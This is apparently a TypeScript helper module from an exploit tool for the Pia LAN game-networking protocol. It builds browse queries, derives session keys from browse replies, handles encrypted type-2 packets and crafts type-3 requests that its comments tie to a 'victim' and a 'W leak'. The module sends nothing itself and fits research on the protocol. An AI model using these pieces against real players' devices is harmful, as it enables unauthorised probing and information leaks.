/**
 * Shared Pia LAN wire helpers: protocol sub-message header/parser, type-0
 * browse query/tail/K_pia derivation, type-2 encrypted transport, and the
 * shared LAN type-3 request/reply layout.
 * Pure buffer manipulation only; no sockets or timers in this module.
 */

import { K_FIXED, TYPE2_MAGIC } from "./constants.ts";
import { aes128EcbEncrypt, aes128GcmDecrypt, aes128GcmEncrypt, deriveKPiaFromTail } from "./crypto.ts";
import { checkU64 } from "./check.ts";
import { ipv4ToUint32, parseIpv4 } from "./ipv4.ts";

export interface WValues {
  w20: bigint;
  w28: number;
  w2c: number;
}

export interface ParsedProtocolMessage {
  flags: number;
  declaredBodyLen: number;
  key: bigint;
  token: bigint;
  proto: number;
  body: Buffer;
}

export interface EncryptedType2Packet {
  packet: Buffer;
  iv: Buffer;
  plaintext: Buffer;
}

export interface DecryptedType2Reply {
  plaintext: Buffer;
  ivIp: string;
  iv: Buffer;
}

export interface Type0Query {
  packet: Buffer;
  keyReq: Buffer;
  iv: Buffer;
  ciphertext: Buffer;
  tag: Buffer;
}

export function protoHeader(
  bodyLen: number,
  proto: number,
  options: { flags?: number; key?: bigint; token?: bigint } = {}
): Buffer {
  if (!Number.isInteger(bodyLen) || bodyLen < 0 || bodyLen > 0xffff) {
    throw new RangeError(`Protocol body length out of u16 range: ${bodyLen}`);
  }
  if (!Number.isInteger(proto) || proto < 0 || proto > 0xffff) {
    throw new RangeError(`Protocol id out of u16 range: ${proto}`);
  }
  const flags = options.flags ?? 1;
  const key = checkU64(options.key ?? 0n, "protocol key");
  const token = checkU64(options.token ?? 0n, "protocol token");
  const header = Buffer.alloc(0x18);
  header[0] = flags & 0xff;
  header.writeUInt16BE(bodyLen, 1);
  header.writeBigUInt64BE(key, 3);
  header.writeBigUInt64BE(token, 0x0b);
  header.writeUInt16BE(proto, 0x13);
  return header;
}

function padPayloadWith0xff(payload: Buffer): Buffer {
  const rem = payload.length % 16;
  if (rem === 0) {
    return Buffer.from(payload);
  }
  return Buffer.concat([payload, Buffer.alloc(16 - rem, 0xff)]);
}

/**
 * Build an encrypted Pia type-2 packet.
 *
 * Wire: magic[4] | type=2 | byte05 | zeros | seq[8 at 0x0c] | tag[16] | ciphertext
 * IV:   be32(source_ipv4) || byte05 || wire[0x0d..0x13]   (12 bytes)
 * Plaintext is the protocol payload padded with 0xFF to 16 bytes; empty AAD.
 */
export function makeType2Packet(
  payload: Buffer,
  key: Buffer,
  sourceIp: string,
  seq: bigint,
  byte05 = 0
): EncryptedType2Packet {
  if (!Number.isInteger(byte05) || byte05 < 0 || byte05 > 0xff) {
    throw new RangeError(`byte05 out of range: ${byte05}`);
  }
  const seqChecked = checkU64(seq, "type2 seq");
  const plaintext = padPayloadWith0xff(payload);
  const header = Buffer.alloc(0x14);
  TYPE2_MAGIC.copy(header, 0);
  header[4] = 2;
  header[5] = byte05;
  header.writeBigUInt64BE(seqChecked, 0x0c);
  const iv = Buffer.concat([parseIpv4(sourceIp), Buffer.from([byte05]), header.subarray(0x0d, 0x14)]);
  if (iv.length !== 12) {
    throw new Error(`Internal error: type-2 IV length ${iv.length}`);
  }
  const { ciphertext, tag } = aes128GcmEncrypt(key, iv, plaintext);
  const packet = Buffer.concat([header, tag, ciphertext]);
  return { packet, iv, plaintext };
}

export function isType2Packet(packet: Buffer): boolean {
  return packet.length >= 0x24 && packet.subarray(0, 4).equals(TYPE2_MAGIC) && packet[4] === 2;
}

/**
 * Decrypt a type-2 reply. Candidate IV IPs are tried in order; the victim's
 * outbound packets use its LAN IPv4 in the IV even when the datagram is
 * delivered over loopback, so victimLanIp must come first.
 */
export function decryptType2Reply(packet: Buffer, key: Buffer, candidateIps: string[]): DecryptedType2Reply {
  if (!isType2Packet(packet)) {
    throw new Error("Not a type-2 Pia packet");
  }
  const tag = packet.subarray(0x14, 0x24);
  const ciphertext = packet.subarray(0x24);
  const tried = new Set<string>();
  let lastError: Error | null = null;
  for (const ip of candidateIps) {
    if (tried.has(ip)) continue;
    tried.add(ip);
    const iv = Buffer.concat([parseIpv4(ip), packet.subarray(5, 6), packet.subarray(0x0d, 0x14)]);
    try {
      const plaintext = aes128GcmDecrypt(key, iv, ciphertext, tag);
      return { plaintext, ivIp: ip, iv };
    } catch (err) {
      lastError = err as Error;
    }
  }
  throw new Error(
    `Type-2 reply decryption failed for IV IPs [${[...tried].join(", ")}]: ${lastError?.message ?? "unknown error"}`
  );
}

export function parseProtocolMessage(plaintext: Buffer): ParsedProtocolMessage | null {
  if (plaintext.length < 0x18) {
    return null;
  }
  const flags = plaintext[0];
  const declaredBodyLen = plaintext.readUInt16BE(1);
  const key = plaintext.readBigUInt64BE(3);
  const token = plaintext.readBigUInt64BE(0x0b);
  const proto = plaintext.readUInt16BE(0x13);
  const end = Math.min(plaintext.length, 0x18 + declaredBodyLen);
  const body = plaintext.subarray(0x18, end);
  return { flags, declaredBodyLen, key, token, proto, body };
}

/**
 * Active type-0 UDP :30000 browse query (fixed-key challenge).
 * Returns the exact 0x369-byte packet to send plus intermediate crypto values
 * for tests/diagnostics.
 */
export function buildType0Query(
  broadcastIp: string,
  seq = 0x1122334455667788n,
  nonce: Buffer = Buffer.from([0, 1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13, 14, 15])
): Type0Query {
  if (nonce.length !== 16) {
    throw new Error(`Type-0 nonce must be 16 bytes, got ${nonce.length}`);
  }
  const seqChecked = checkU64(seq, "type0 seq");
  const keyReq = aes128EcbEncrypt(K_FIXED, nonce);
  const iv = Buffer.concat([parseIpv4(broadcastIp), Buffer.alloc(8)]);
  iv.writeBigUInt64BE(seqChecked, 4);
  const challenge = Buffer.alloc(0x100);
  for (let i = 0; i < challenge.length; i += 1) {
    challenge[i] = (i * 7) & 0xff;
  }
  const { ciphertext, tag } = aes128GcmEncrypt(keyReq, iv, challenge);
  const packet = Buffer.alloc(0x369);
  packet[0] = 0;
  packet.writeUInt32BE(0x23a, 1);
  packet[0x23f] = 1;
  packet[0x240] = 1;
  packet.writeBigUInt64BE(seqChecked, 0x241);
  nonce.copy(packet, 0x249);
  tag.copy(packet, 0x259);
  ciphertext.copy(packet, 0x269);
  return { packet, keyReq, iv, ciphertext, tag };
}

export interface BrowseHostConnectionInfo {
  /** Host IPv4 (BE32 at reply+0x1b4). */
  ipv4U32: number;
  /** Host station UDP port (BE16 at reply+0x1b8). */
  port: number;
  /** Type-3 dest ID field: BE32((low16(hostIPv4)<<16)|port). */
  field: number;
  /** Full connection id u64 (BE64 at reply+0x1ba) = (IPv4<<32)|port. */
  connectionId: bigint;
}

/** Parse the serialized host StationConnectionInfo embedded in a 0x551 browse reply. */
export function parseBrowseHostConnectionInfo(reply: Buffer): BrowseHostConnectionInfo | null {
  if (reply.length !== 0x551) return null;
  const ipv4U32 = reply.readUInt32BE(0x1b4);
  const port = reply.readUInt16BE(0x1b8);
  const connectionId = reply.readBigUInt64BE(0x1ba);
  if (ipv4U32 === 0 || port === 0) return null;
  const expectedId = (BigInt(ipv4U32) << 32n) | BigInt(port);
  if (connectionId !== 0n && connectionId !== expectedId) {
    // Fall back to the explicit IPv4/port fields at +0x1b4/+0x1b8.
  }
  const field = (((ipv4U32 & 0xffff) << 16) | (port & 0xffff)) >>> 0;
  return { ipv4U32, port, field, connectionId: connectionId === 0n ? expectedId : connectionId };
}

export function extractBrowseTail(reply: Buffer): Buffer {
  if (reply.length !== 0x551) {
    throw new Error(`Expected 0x551-byte browse reply, got 0x${reply.length.toString(16)}`);
  }
  return Buffer.from(reply.subarray(0x517 - 0x20, 0x517));
}

export function deriveKPiaFromBrowseReply(reply: Buffer): {
  tail: Buffer;
  kPia: Buffer;
  hostConnectionId: BrowseHostConnectionInfo | null;
} {
  const tail = extractBrowseTail(reply);
  return { tail, kPia: deriveKPiaFromTail(tail), hostConnectionId: parseBrowseHostConnectionInfo(reply) };
}

/**
 * Wrap a protocol payload in a plaintext Pia type-1 outer header (0x24 bytes)
 * and enforce the Pia Packet validate raw-length cap 0x5c0.
 */
export function buildPlainType1Packet(payload: Buffer, maxRawLen = 0x5c0): Buffer {
  const rawLen = 0x24 + payload.length;
  if (rawLen > maxRawLen) {
    throw new RangeError(
      `Plaintext Pia packet length 0x${rawLen.toString(16)} exceeds max raw length 0x${maxRawLen.toString(16)}`
    );
  }
  const header = Buffer.alloc(0x24);
  TYPE2_MAGIC.copy(header, 0);
  header[4] = 1;
  return Buffer.concat([header, payload]);
}

/**
 * Plaintext Pia type-1 LAN type-3 0x4400 host-message request (0x4c bytes,
 * protocol flags 0x01, body length 0x10, body[0]=3,
 * body[0xc..0xf]=BE32((low16(victimIPv4)<<16)|portCandidate)).
 * Used by the v3 W leak and by the --version auto family probe.
 */
export function buildPlainType3Packet(victimLanIp: string, portCandidate: number): Buffer {
  return buildPlainType1Packet(buildType3Request(victimLanIp, portCandidate));
}

/** LAN type-3 request using the exact host connection-ID field (from browse reply). */
export function buildType3RequestFromField(field: number): Buffer {
  if (!Number.isInteger(field) || field < 0 || field > 0xffffffff) {
    throw new RangeError(`Type-3 dest field out of u32 range: ${field}`);
  }
  const body = Buffer.alloc(0x10);
  body[0] = 3;
  body.writeUInt32BE(field >>> 0, 0x0c);
  return Buffer.concat([protoHeader(0x10, 0x4400), body]);
}

export function buildPlainType3PacketForField(field: number): Buffer {
  return buildPlainType1Packet(buildType3RequestFromField(field));
}

/**
 * LAN type-3 request (protocol 0x4400, body length 0x10).
 * body[0xc..0xf] = BE32((low16(victim_lan_ipv4) << 16) | port_candidate)
 */
export function buildType3Request(victimLanIp: string, portCandidate: number): Buffer {
  if (!Number.isInteger(portCandidate) || portCandidate < 0 || portCandidate > 0xffff) {
    throw new RangeError(`Type-3 port candidate out of u16 range: ${portCandidate}`);
  }
  const victim = ipv4ToUint32(victimLanIp);
  const body = Buffer.alloc(0x10);
  body[0] = 3;
  const field = (((victim & 0xffff) << 16) | (portCandidate & 0xffff)) >>> 0;
  body.writeUInt32BE(field, 0x0c);
  return Buffer.concat([protoHeader(0x10, 0x4400), body]);
}

export function parseType3ReplyPlaintext(plaintext: Buffer): WValues | null {
  const parsed = parseProtocolMessage(plaintext);
  if (!parsed || parsed.proto !== 0x4400 || parsed.body.length < 0x26) {
    return null;
  }
  const body = parsed.body;
  const w20 = body.readBigUInt64BE(0x16);
  const w28 = body.readUInt32BE(0x1e);
  const w2c = body.readUInt32BE(0x22);
  return { w20, w28, w2c };
}
